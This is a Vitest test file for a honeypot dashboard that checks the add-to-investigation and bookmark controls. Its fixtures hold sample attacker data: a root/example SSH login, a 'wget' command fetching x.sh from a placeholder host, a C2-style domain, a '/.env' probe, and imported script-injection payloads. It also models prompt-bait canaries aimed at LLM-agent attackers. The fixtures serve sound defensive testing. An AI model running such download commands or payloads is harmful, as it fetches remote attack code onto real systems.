// @vitest-environment jsdom
import { NextRequest } from "next/server"
import { act, cleanup, configure, fireEvent, render, screen, waitFor } from "@testing-library/react"
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest"
import { AnalysisView, EnrichmentView } from "@/components/analysis"
import { ArtifactCard, ArtifactUrlList, ShortHash } from "@/components/artifacts"
import { AttackLabel, AttackText } from "@/components/attack"
import { DrillProvider, useDrill, type DrillApi } from "@/components/drill/drill"
import { NotebookProvider } from "@/components/notebook/provider"
import { RankList } from "@/components/overview/bar-list"
import { CredentialsCard } from "@/components/overview/credentials-card"
import { LiveFeed } from "@/components/overview/live-feed"
import { StaticAnalysisView } from "@/components/static-analysis"
import { SidebarProvider } from "@/components/ui/sidebar"
import { TooltipProvider } from "@/components/ui/tooltip"
import { analysisOf, enrichmentOf } from "@/lib/analysis"
import { artifactOf } from "@/lib/artifacts"
import { SnapshotLine } from "@/components/notebook/shared"
import { canaryOf } from "@/lib/canary"
import { translator } from "@/lib/i18n"
import { exportMarkdown } from "@/lib/notebook/export"
import { canaryItem, guessType, itemHref, seenIn, valueItem } from "@/lib/notebook/items"
import { eventValue, keyOf, readSnapshot } from "@/lib/notebook/types"
import { staticOf } from "@/lib/static-analysis"
import type { GideonEvent } from "@/lib/types"
import { assertNoLiveMarkup, ATTR_BREAK, SCRIPT } from "./payloads"
import { A, analysis, canary, ev, http, iso, MIN, newestFirst, SHA } from "./thread-events"

// The "+" and the star where the dashboard shows indicators, on the real pages and panels.

const log = vi.hoisted(() => ({ events: [] as unknown[], derived: new Map<string, unknown>() }))
vi.mock("@/lib/server/events", async (original) => ({
  ...(await original<typeof import("@/lib/server/events")>()),
  derivedFromEvents: log.derived,
  loadEvents: async () => ({ events: log.events, source: "log", file: "x" }),
}))
vi.mock("@/lib/server/geo", async (original) => ({ ...(await original<typeof import("@/lib/server/geo")>()), loadGeo: async () => null }))
const nav = vi.hoisted(() => ({ search: "" }))
vi.mock("next/navigation", () => ({
  useSearchParams: () => new URLSearchParams(nav.search),
  usePathname: () => "/",
  useRouter: () => ({ push: () => {}, replace: () => {}, refresh: () => {}, prefetch: () => {} }),
}))

import AnalystPage from "@/app/analyst/page"
import ArtifactsPage from "@/app/artifacts/page"
import AttackPage from "@/app/attack/page"
import EventsPage from "@/app/events/page"
import { GET as automation } from "@/app/api/threads/automation/route"
import { GET as techniques } from "@/app/api/threads/techniques/route"
import SessionsPage from "@/app/sessions/page"
import { GET as threads } from "@/app/api/threads/route"
import { GET as attacker } from "@/app/api/threads/attacker/route"
import { GET as threadEvents } from "@/app/api/threads/events/route"
import { GET as related } from "@/app/api/threads/related/route"
import { GET as session } from "@/app/api/insights/session/route"
import { GET as ip } from "@/app/api/insights/ip/route"
import { GET as events } from "@/app/api/events/route"
import { GET as artifacts } from "@/app/api/artifacts/route"
import { GET as analyses } from "@/app/api/analyses/route"

const ROUTES: Record<string, (req: NextRequest) => Response | Promise<Response>> = {
  "/api/threads/automation": automation, "/api/threads/techniques": techniques,
  "/api/threads": threads,"/api/threads/attacker": attacker, "/api/threads/events": threadEvents, "/api/threads/related": related,
  "/api/insights/session": session, "/api/insights/ip": ip, "/api/events": events, "/api/artifacts": artifacts, "/api/analyses": analyses,
  "/api/notebook": () => Response.json({ investigations: [], bookmarks: [], members: {}, damaged: [] }),
}

const NOW = Date.now()
const at = (m: number) => iso(NOW - m * MIN)
const LOGIN = { User: "root", Password: "example", Client: "SSH-2.0-Go" }
const URL_ = "http://192.0.2.9/x.sh"
const SHA1 = "b".repeat(40)
const MD5 = "c".repeat(32)
const FILE = { SHA256: SHA, SHA1, MD5, Size: 12, Source: "http_body", MimeType: "text/plain" }
const COMMAND = ev({ ID: "s1", DateTime: at(47), ...LOGIN, Command: `wget ${URL_}`, ArtifactURLs: [URL_] })
const UPLOAD = http({ ID: "s1", DateTime: at(44), Msg: "Artifact captured", Artifact: FILE })
const VERDICT = analysis({ ID: "s1", DateTime: at(43), Analysis: { Status: "ok", Summary: "Used T1105.", Risk: "high", Techniques: ["T1059.004"], IOCs: ["192.0.2.9", "x.sh", "c2.example.com", "something odd"] } })
const CANARY = canary({ ID: "s1", DateTime: at(42) })
const BAIT_ID = "prompt-bait-ssh-22-readme-0123456789"
const BAIT = canary({ ID: "s1", DateTime: at(41), Canary: { CanaryID: BAIT_ID, Type: "prompt_bait", Label: "README note", Where: "command", Action: "echo", FirstHit: true, HitCount: 1 } })
const WEB = http({ ID: "h1", DateTime: at(20), RequestURI: "/.env", UserAgent: "scanner/1.0" })
const ALL = [ev({ ID: "s1", DateTime: at(50), Status: "Start", ...LOGIN }), COMMAND, UPLOAD, VERDICT, CANARY, WEB]

// A failure needs no print of the whole page.
configure({ asyncUtilTimeout: 4000, getElementError: (message) => new Error(message ?? "") })

beforeEach(() => {
  localStorage.setItem("lang", "en")
  log.derived.clear()
  log.events = newestFirst(ALL)
  nav.search = "range=all"
  vi.stubGlobal("matchMedia", () => ({ matches: false, addEventListener() {}, removeEventListener() {} }))
  vi.stubGlobal("fetch", vi.fn(async (input: RequestInfo | URL) => {
    const req = new NextRequest(new URL(String(input), "http://localhost"))
    return ROUTES[req.nextUrl.pathname]?.(req) ?? Response.json({ error: "not found" }, { status: 404 })
  }))
})
afterEach(() => {
  cleanup()
  vi.unstubAllGlobals()
})

const show = (ui: React.ReactNode) =>
  render(<NotebookProvider><TooltipProvider><SidebarProvider><DrillProvider>{ui}</DrillProvider></SidebarProvider></TooltipProvider></NotebookProvider>)
function Open({ what }: { what: (drill: DrillApi) => void }) {
  const drill = useDrill()
  return <i data-testid="open" onClick={() => what(drill)} />
}
const openPanel = (what: (drill: DrillApi) => void) => {
  show(<Open what={what} />)
  act(() => screen.getByTestId("open").click())
}

/** What can be added, as "type: name", each once. */
const offered = () => [
  ...new Set([...document.querySelectorAll<HTMLElement>("[data-slot=add-to-investigation]")].map((s) => `${s.dataset.type}: ${s.querySelector("button")!.getAttribute("aria-label")!.replace(/^Add ([^]*) to an investigation$/, "$1")}`)),
]
const stars = () => screen.queryAllByRole("button", { name: "Add bookmark" })
/** Waits until all of these are offered. Buttons and links must not contain each other: a click would do both. */
async function expectOffered(...names: string[]) {
  await waitFor(() => expect(names.filter((n) => !offered().includes(n)), `only offered: ${offered().join(" | ")}`).toEqual([]))
  expect(document.querySelectorAll("button button, button a, a button, a a, label button").length).toBe(0)
}
const IP = `ip: ${A}`
const EVENT = `event: $ wget ${URL_}`
const SESSION = `session: ${A} · root · SSH decoy`
const UNIX_SHELL = "technique: T1059.004 Command and Scripting Interpreter: Unix Shell"

describe("pages", () => {
  it("events: a star and + per event, and + per source IP, that don't open the row", async () => {
    show(<EventsPage />)
    await expectOffered(IP, EVENT)
    expect(stars()).toHaveLength(ALL.length)
    fireEvent.click(screen.getAllByRole("button", { name: `Add ${A} to an investigation` })[0])
    await screen.findByLabelText("Investigation title")
    expect(screen.queryByText("Event details")).toBeNull()
  })

  it.each([
    ["range=all", [IP], 0],
    ["range=all&view=sessions", [IP, SESSION], 2],
    [`range=all&ip=${A}`, [IP, SESSION, EVENT, `sha256: ${SHA}`, `url: ${URL_}`], null],
  ] as const)("sessions with %s", async (search, names, count) => {
    nav.search = search
    show(<SessionsPage />)
    await expectOffered(...names)
    if (count !== null) expect(stars()).toHaveLength(count)
  })

  it("artifacts", async () => {
    show(<ArtifactsPage />)
    await expectOffered(IP, `sha256: ${SHA}`)
    expect(stars()).toHaveLength(1)
  })

  it("analyst", async () => {
    show(<AnalystPage />)
    await expectOffered(IP, UNIX_SHELL)
    expect(stars()).toHaveLength(1)
  })

  it.each([["attack", UNIX_SHELL], ["atlas", "technique: AML.T0051 LLM Prompt Injection"]])("the heatmap on tab %s", async (tab, name) => {
    nav.search = `range=all&tab=${tab}`
    log.events = newestFirst([...ALL, analysis({ ID: "s1", DateTime: at(1), Analysis: { Status: "ok", Techniques: ["T1059.004", "AML.T0051"] } })])
    show(<AttackPage />)
    await expectOffered(name)
  })
  it("AI-driven attackers: the session, its IP and gideon's reason codes, not a reason in words", async () => {
    nav.search = "range=all&tab=ai"
    const Automation = { Driver: "llm_agent", Confidence: 0.8, Reasons: ["regular_timing", "a_new_code", "In words"] }
    log.events = newestFirst([...ALL, analysis({ ID: "s1", DateTime: at(1), Analysis: { Status: "ok", Automation } })])
    show(<AttackPage />)
    await expectOffered(IP, "automation_reason: regular_timing", "automation_reason: a_new_code")
    expect(offered().filter((x) => x.startsWith("automation_reason"))).toHaveLength(2)
    expect(offered().some((x) => x.startsWith("session: "))).toBe(true)
    expect(stars()).toHaveLength(1)
  })
  it("AI-driven attackers: the prompt bait a session took", async () => {
    nav.search = "range=all&tab=ai"
    log.events = newestFirst([...ALL, BAIT])
    show(<AttackPage />)
    await expectOffered("canary: README note")
  })
})

it("prompt bait keeps its ID, type and action, and shows and exports them", () => {
  const item = canaryItem(canaryOf(BAIT)!, seenIn(BAIT))
  expect(keyOf(item.type, item.value)).toBe(`canary:${BAIT_ID}`)
  const snapshot = readSnapshot(item.snapshot, () => null)
  expect(snapshot).toMatchObject({ title: "README note", ip: A, canaryType: "prompt_bait", canaryAction: "echo" })
  const saved = { key: `canary:${BAIT_ID}`, type: item.type, value: item.value, snapshot, addedAt: at(1), comments: [] }
  const { container } = show(<SnapshotLine item={saved} />)
  expect(container.textContent).toContain("Prompt bait")
  expect(container.textContent).toContain("What it did: Did what the planted text asks")
  const md = exportMarkdown([{ id: "1", title: "Case", status: "open", summary: "", createdAt: at(1), updatedAt: at(1), items: [saved], entries: [] }], null, translator("en"), { raw: false, now: at(0) })
  for (const text of [BAIT_ID, "` prompt_bait `", "What it did: ` echo `"]) expect(md).toContain(text)
})

describe("panels", () => {
  it.each([
    ["a command", COMMAND, [IP, EVENT, `session: ${A} · SSH decoy`, "credential: root / example", "client: SSH-2.0-Go", `command: wget ${URL_}`, `url: ${URL_}`]],
    ["a request", WEB, [IP, "path: /.env", "client: scanner/1.0"]],
    ["a captured file", UPLOAD, [`sha256: ${SHA}`, `sha1: ${SHA1}`, `md5: ${MD5}`]],
    ["a used canary", CANARY, ["canary: Backup key"]],
    ["prompt bait", BAIT, ["canary: README note"]],
  ])("the event of %s", async (_, event, names) => {
    openPanel((d) => d.openEvent(event))
    await expectOffered(...names)
    expect(stars().length).toBeGreaterThan(0)
  })
  it("a session: itself and each of its events", async () => {
    openPanel((d) => d.openSession("s1"))
    await expectOffered(IP, SESSION, "credential: root / example", "client: SSH-2.0-Go", EVENT, `url: ${URL_}`, `sha256: ${SHA}`)
    expect(stars().length).toBeGreaterThan(2)
  })
  it("an IP: its sessions, credentials, commands, paths, clients, files and events", async () => {
    openPanel((d) => d.openIp(A))
    await expectOffered(IP, SESSION, "credential: root / example", `command: wget ${URL_}`, "path: /.env", "client: scanner/1.0", EVENT, `sha256: ${SHA}`)
  })
})

describe("shared parts", () => {
  it("analysis and enrichment: indicators whose kind is clear, and techniques", async () => {
    show(<><AnalysisView analysis={analysisOf(VERDICT)!} /><EnrichmentView enrichment={enrichmentOf(ev({ Enrichment: { ReverseDNS: ["host.example.net"] } }))!} /></>)
    await expectOffered("ip: 192.0.2.9", "domain: c2.example.com", "domain: host.example.net", UNIX_SHELL)
    expect(offered()).toHaveLength(4)
  })
  it("an analysis with gideon's view of the driver: its reason codes", async () => {
    show(<AnalysisView analysis={analysisOf(analysis({ Analysis: { Status: "ok", Automation: { Driver: "llm_agent", Confidence: 0.8, Reasons: ["regular_timing", "In words"] } } }))!} />)
    await expectOffered("automation_reason: regular_timing")
    expect(offered()).toHaveLength(1)
  })

  it("static analysis: addresses, domains and URLs, not keywords", async () => {
    const found = { ...staticOf(ev({ Msg: "Artifact analysis", Artifact: FILE, Analysis: { Status: "ok" }, Static: { RiskScore: 10 } }))! }
    const list = (...items: string[]) => ({ items, total: items.length })
    found.iocs = { ...found.iocs, urls: list(URL_), ips: list("192.0.2.9"), domains: list("c2.example.com"), keywords: list("wget") }
    show(<StaticAnalysisView analysis={found} file={null} />)
    await expectOffered(`url: ${URL_}`, "ip: 192.0.2.9", "domain: c2.example.com")
    expect(offered().filter((x) => x.endsWith(": wget"))).toEqual([])
  })

  it("lists of hashes, URLs, credentials and ranked values", async () => {
    show(
      <>
        <ShortHash value={SHA} event={UPLOAD} />
        <ArtifactCard artifact={{ ...artifactOf(UPLOAD)!, sha256: "not a hash" }} compact />
        <ArtifactUrlList urls={[URL_]} />
        <CredentialsCard items={[{ user: "admin", password: ATTR_BREAK, count: 2 }]} range="24h" />
        <RankList items={[{ key: SCRIPT, count: 1 }]} hrefFor={() => "/events"} itemFor={(k) => valueItem("command", k)} />
        <RankList items={[{ key: "plain", count: 1 }]} />
      </>,
    )
    await expectOffered(`sha256: ${SHA}`, `url: ${URL_}`, `credential: admin / ${ATTR_BREAK}`, `command: ${SCRIPT}`)
    expect(offered()).toHaveLength(4)
    assertNoLiveMarkup(document.body)
  })

  it("the live feed", async () => {
    show(<LiveFeed />)
    await expectOffered(IP, EVENT)
    expect(stars()).toHaveLength(ALL.length)
  })

  it("a technique: beside its ID, and in the popup of one within a sentence", async () => {
    const name = "T1105 Ingress Tool Transfer"
    show(<AttackLabel id="T1105" />)
    await expectOffered(`technique: ${name}`)
    cleanup()
    show(<p><AttackText text="used T1105 here, and T9999" /></p>)
    const label = await screen.findByRole("button", { name })
    expect(offered()).toEqual([])
    fireEvent.click(label)
    await expectOffered(`technique: ${name}`)
    fireEvent.click(screen.getByRole("button", { name: `Add ${name} to an investigation` }))
    await screen.findByLabelText("Investigation title")
  })
})

describe("items", () => {
  it.each([
    ["192.0.2.1", "ip"], ["2001:db8::1", "ip"], [SHA, "sha256"], [SHA1, "sha1"], [MD5, "md5"], ["ftp://192.0.2.1/a", "url"], ["c2.example.com", "domain"],
    ["install.sh", null], ["/tmp/x", null], ["192[.]0[.]2[.]1", null], ["a b.example.com", null], ["", null],
  ])("takes %s for %s", (value, type) => expect(guessType(value)).toBe(type))

  it("lead back to pages of the dashboard", () => {
    expect(itemHref({ type: "technique", value: "T1059.004" })).toBe("/sessions?range=all&technique=T1059.004")
    expect(new URL(itemHref({ type: "command", value: "a&b=c" })!, "http://x").searchParams.get("command")).toBe("a&b=c")
    const e: Pick<GideonEvent, "ID" | "DateTime"> = { ID: "s1", DateTime: "2026-01-01T00:00:00Z" }
    expect(itemHref({ type: "event", value: eventValue(e) })).toContain(`from=${Date.parse(e.DateTime)}`)
  })
})
